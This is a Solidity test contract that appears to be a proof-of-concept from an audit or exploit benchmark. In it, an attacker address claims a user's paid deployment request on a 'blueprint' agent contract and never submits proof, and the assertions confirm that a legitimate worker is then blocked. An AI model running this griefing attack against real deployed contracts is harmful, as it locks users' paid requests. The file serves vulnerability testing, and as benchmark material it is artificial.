// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L08_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal legitWorker = address(0x1E617);
    address internal user = address(0xB0B);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createAgentWithToken(pid, "proposal", address(0), "https://srv", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
        _setup();

        // Probe before: legit worker claims request A (must succeed)
        bytes32 reqA = _createPaidRequest(bytes32(uint256(1)));
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "claim",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(1)), reqA)
        );
        assertTrue(okBefore, "legit claim before should succeed");

        // Attack: attacker claims request B and never submits proof
        bytes32 reqB = _createPaidRequest(bytes32(uint256(2)));
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(bytes32(uint256(2)), reqB);

        // Attacker tries to look active / unstick via config update (must revert: not deployment owner)
        vm.prank(attacker);
        (bool cfgOk,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector,
                address(mockToken),
                bytes32(uint256(2)),
                reqB,
                "cfg"
            )
        );
        assertFalse(cfgOk, "attacker worker cannot update config");

        // Attacker registers a public key (permissionless) but still never submits proof
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Probe after: legit worker tries to claim the attacker-claimed request B -> reverts (stuck)
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "claim",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(2)), reqB)
        );
        assertFalse(okAfter, "legit claim after should revert (DoS)");
    }
}
